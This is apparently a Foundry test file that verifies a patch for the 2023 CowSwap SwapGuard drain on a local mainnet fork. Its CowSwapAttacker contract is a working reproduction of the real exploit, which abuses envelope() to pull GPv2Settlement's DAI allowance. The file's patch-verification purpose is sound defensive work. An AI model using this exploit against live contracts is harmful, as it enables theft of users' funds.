// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the CowSwap SwapGuard drain (Feb 2023).
//
// The fix (patch/fix.diff): SwapGuard no longer executes caller-supplied interactions.
// envelope() and its raw `target.call(callData)` loop are replaced by the
// makeCheckpoint()/ensureCheckpoint() pair of Barter's replacement SwapGuardV2
// (0xCce534eE5eba0bC94ddBB2B831D264AD86a5FFf4), which only read balances. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/...) compiled
// with the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-02-CowSwap_exp --match-path test/CowSwap_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface ISwapGuard {
    struct Data {
        address target;
        uint256 value;
        bytes callData;
    }

    function envelope(
        Data[] calldata interactions,
        address vault,
        IERC20Min[] calldata tokens,
        uint256[] calldata tokenPrices,
        int256[] calldata balanceChanges,
        uint256 allowedLoss
    ) external;
}

interface ISwapGuardPatched {
    error LostMoreThanAllowed(uint256, uint256);

    function makeCheckpoint(address vault, IERC20Min[] calldata tokens) external;
    function ensureCheckpoint(
        address vault,
        IERC20Min[] calldata tokens,
        uint256[] calldata tokenPrices,
        int256[] calldata balanceChanges,
        uint256 allowedLoss
    ) external;
}

IERC20Min constant DAI = IERC20Min(0x6B175474E89094C44Da98b954EedeAC495271d0F);
address constant SWAP_GUARD = 0xcD07a7695E3372aCD2B2077557DE93e667B92bd8;
address constant GPV2_SETTLEMENT = 0x9008D19f58AAbD9eD0D60971565AA8510560ab41;

/// The DeFiHackLabs attack from test/CowSwap_exp.sol (testExploit), moved into its own
/// contract so it can run against both versions. Same calls, same arguments.
contract CowSwapAttacker {
    function run() external {
        uint256 amount = DAI.balanceOf(GPV2_SETTLEMENT);
        if (DAI.allowance(GPV2_SETTLEMENT, SWAP_GUARD) < amount) {
            amount = DAI.allowance(GPV2_SETTLEMENT, SWAP_GUARD);
        }
        bytes memory callDatas =
            abi.encodeWithSignature("transferFrom(address,address,uint256)", GPV2_SETTLEMENT, address(this), amount);
        ISwapGuard.Data[] memory interactions = new ISwapGuard.Data[](1);
        interactions[0] = ISwapGuard.Data({target: address(DAI), value: 0, callData: callDatas});
        address vault = address(this);
        IERC20Min[] memory tokens = new IERC20Min[](1);
        tokens[0] = DAI;
        uint256[] memory tokenPrices = new uint256[](1);
        tokenPrices[0] = 0;
        int256[] memory balanceChanges = new int256[](1);
        balanceChanges[0] = 0;
        uint256 allowedLoss = type(uint256).max;
        ISwapGuard(SWAP_GUARD).envelope(interactions, vault, tokens, tokenPrices, balanceChanges, allowedLoss);
    }
}

contract CowSwapPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xcd07a7695e3372acd2b2077557de93e667b92bd8.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 16_574_048);
        vm.label(address(DAI), "DAI");
        vm.label(SWAP_GUARD, "SwapGuard");
        vm.label(GPV2_SETTLEMENT, "GPv2Settlement");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(SWAP_GUARD, code);
    }

    /// Control: the unpatched guard lets anyone spend GPv2Settlement's DAI allowance.
    function test_vulnerable_exploitDrainsSettlementDai() public {
        uint256 settlementBefore = DAI.balanceOf(GPV2_SETTLEMENT);
        CowSwapAttacker attacker = new CowSwapAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker DAI", DAI.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: GPv2Settlement DAI after", DAI.balanceOf(GPV2_SETTLEMENT), 18);
        assertEq(DAI.balanceOf(address(attacker)), settlementBefore, "attacker takes the whole balance");
        assertEq(DAI.balanceOf(GPV2_SETTLEMENT), 0, "GPv2Settlement drained");
    }

    /// The patched guard: the same attack reverts and GPv2Settlement keeps its DAI.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 settlementBefore = DAI.balanceOf(GPV2_SETTLEMENT);
        uint256 allowanceBefore = DAI.allowance(GPV2_SETTLEMENT, SWAP_GUARD);
        CowSwapAttacker attacker = new CowSwapAttacker();
        vm.expectRevert(bytes(""));
        attacker.run();
        emit log_named_decimal_uint("patched: GPv2Settlement DAI before", settlementBefore, 18);
        emit log_named_decimal_uint("patched: GPv2Settlement DAI after", DAI.balanceOf(GPV2_SETTLEMENT), 18);
        assertEq(DAI.balanceOf(GPV2_SETTLEMENT), settlementBefore, "settlement keeps its DAI");
        assertEq(DAI.balanceOf(address(attacker)), 0, "attacker gets nothing");
        // The standing allowance is still there, but nothing in the guard can spend it.
        assertEq(DAI.allowance(GPV2_SETTLEMENT, SWAP_GUARD), allowanceBefore, "allowance untouched");
    }

    /// The patched guard still does its job: a checkpoint around a swap passes when the
    /// vault got what it expected and reverts with LostMoreThanAllowed when it lost too much.
    function test_patched_checkpointGuardStillWorks() public {
        _applyPatch();
        ISwapGuardPatched guard = ISwapGuardPatched(SWAP_GUARD);
        address vault = makeAddr("vault");
        address counterparty = makeAddr("counterparty");
        deal(address(DAI), vault, 1_000 ether);
        deal(address(DAI), counterparty, 1_000 ether);

        IERC20Min[] memory tokens = new IERC20Min[](1);
        tokens[0] = DAI;
        uint256[] memory prices = new uint256[](1);
        prices[0] = 1;
        int256[] memory changes = new int256[](1);
        changes[0] = 100 ether; // the vault expects to receive 100 DAI

        // Honest flow: the vault receives 100 DAI between the two checks -> passes.
        guard.makeCheckpoint(vault, tokens);
        vm.prank(counterparty);
        DAI.transfer(vault, 100 ether);
        guard.ensureCheckpoint(vault, tokens, prices, changes, 0);
        assertEq(DAI.balanceOf(vault), 1_100 ether);

        // Bad fill: the vault loses 50 DAI instead of gaining 100 -> loss 150 DAI > 10 DAI allowed.
        guard.makeCheckpoint(vault, tokens);
        vm.prank(vault);
        DAI.transfer(counterparty, 50 ether);
        vm.expectRevert(abi.encodeWithSelector(ISwapGuardPatched.LostMoreThanAllowed.selector, 150 ether, 10 ether));
        guard.ensureCheckpoint(vault, tokens, prices, changes, 10 ether);
    }
}
